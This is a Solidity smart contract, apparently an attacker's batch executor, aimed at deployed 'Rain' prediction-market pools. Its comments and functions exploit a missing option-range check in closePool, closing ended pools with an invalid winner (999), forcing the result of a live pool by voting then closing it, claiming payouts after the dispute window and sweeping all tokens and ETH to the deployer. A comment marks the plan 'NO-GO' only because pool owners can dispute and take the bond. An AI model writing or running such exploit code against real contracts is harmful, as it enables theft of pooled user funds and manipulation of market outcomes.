// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IERC20X {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address who) external view returns (uint256);
}

interface IRainPoolX {
    function closePool(uint256 proposedWinner) external;
    function enterOption(uint256 option, uint256 amount) external;
    function claim() external;
    function baseToken() external view returns (address);
}

/// @notice EX-70 batch executor for the permissionless Rain closePool(uint256) path.
/// Goes through the real deployed diamond resolution/claim facets:
///  - closeInvalid: closePool(999) on ended non-AI pools (missing 1..numberOfOptions range check),
///  - closeLive: enterOption(3,3 USDT) then closePool(3) on the live non-AI pool,
///  - claimAll: claim() after DISPUTE_WINDOW (7202s) for all pools,
///  - sweep: return all USDT/RAIN and ETH to beneficiary (the deploying EOA).
/// NO-GO: all 53 vulnerable pools have the pool owner as a voter who can call openDispute()
/// within the 2-hour window and make the attacker lose the bond.
contract RainExecutor {
    address payable public immutable beneficiary;

    constructor() { beneficiary = payable(msg.sender); }

    receive() external payable {}

    function closeInvalid(address[] calldata pools) external {
        require(msg.sender == beneficiary, "only beneficiary");
        for (uint256 i = 0; i < pools.length; i++) {
            address token = IRainPoolX(pools[i]).baseToken();
            IERC20X(token).approve(pools[i], type(uint256).max);
            IRainPoolX(pools[i]).closePool(999);
        }
    }

    function closeLive(address pool, uint256 option, uint256 voteAmount) external {
        require(msg.sender == beneficiary, "only beneficiary");
        address token = IRainPoolX(pool).baseToken();
        IERC20X(token).approve(pool, type(uint256).max);
        IRainPoolX(pool).enterOption(option, voteAmount);
        IRainPoolX(pool).closePool(option);
    }

    function claimAll(address[] calldata pools) external {
        require(msg.sender == beneficiary, "only beneficiary");
        for (uint256 i = 0; i < pools.length; i++) {
            IRainPoolX(pools[i]).claim();
        }
    }

    function sweep(address[] calldata tokens) external {
        require(msg.sender == beneficiary, "only beneficiary");
        for (uint256 i = 0; i < tokens.length; i++) {
            uint256 bal = IERC20X(tokens[i]).balanceOf(address(this));
            if (bal > 0) IERC20X(tokens[i]).transfer(beneficiary, bal);
        }
        (bool ok,) = beneficiary.call{value: address(this).balance}("");
        require(ok, "eth sweep");
    }
}
